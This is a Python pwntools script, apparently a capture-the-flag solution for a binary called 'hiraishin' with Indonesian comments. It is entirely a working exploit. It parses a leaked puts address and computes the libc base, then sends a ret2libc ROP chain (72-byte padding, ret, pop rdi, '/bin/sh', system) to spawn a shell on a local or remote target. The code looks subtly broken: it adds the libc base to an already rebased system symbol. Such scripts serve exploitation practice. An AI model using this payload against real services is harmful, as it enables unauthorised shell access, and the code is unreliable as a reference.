
#!/usr/bin/env python3
from pwn import *
import re
import sys

context.arch = 'amd64'
context.log_level = 'info'

elf = ELF('./hiraishin', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

OFFSET = 72

# Gadget
POP_RDI_OFFSET = 0x2a3e5
RET = 0x40101a

def start():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process('./hiraishin')

io = start()

# Baca banner dan leak
data = io.recvuntil(b'Jurus andalan kamu:')
print(data.decode(errors='ignore'))

match = re.search(rb'jejak chakra Minato: (0x[0-9a-fA-F]+)', data)

if not match:
    log.error("Leak libc tidak ditemukan")

leak = int(match.group(1), 16)
log.success(f"puts leak = {hex(leak)}")

# Hitung libc base
libc.address = leak - libc.symbols['puts']

log.success(f"libc base = {hex(libc.address)}")
log.success(f"system = {hex(libc.symbols['system'] + libc.address)}")

pop_rdi = libc.address + POP_RDI_OFFSET
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.symbols['system'] + libc.address

# ROP chain
payload = flat(
    b'A' * OFFSET,
    RET,
    pop_rdi,
    binsh,
    system
)

log.info(f"Payload length = {len(payload)}")
io.send(payload)

io.interactive()
